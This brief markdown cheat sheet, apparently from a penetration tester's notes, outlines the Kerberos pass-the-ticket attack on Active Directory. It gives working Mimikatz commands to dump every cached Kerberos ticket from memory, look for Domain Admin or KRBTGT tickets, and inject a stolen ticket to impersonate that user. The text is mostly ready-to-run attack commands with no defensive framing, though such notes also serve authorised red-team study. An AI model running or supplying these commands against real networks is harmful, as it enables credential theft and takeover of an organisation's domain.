- Pass the ticket attack. 
- Impersonating users on an AD domain
- Use mimikatz to get all the kerberos tickets
  - Check to see if there are any kerberos tickets for the DA
  - Want KRBTGT tickets which might be cached. 

## Mimikatz

```
privilege::debug
sekurlsa::tickets /export

```

Have a look through the tickets 



To reuse a ticket:

```
privilege::debug
kerberos::ptt ticket.kirbi
```

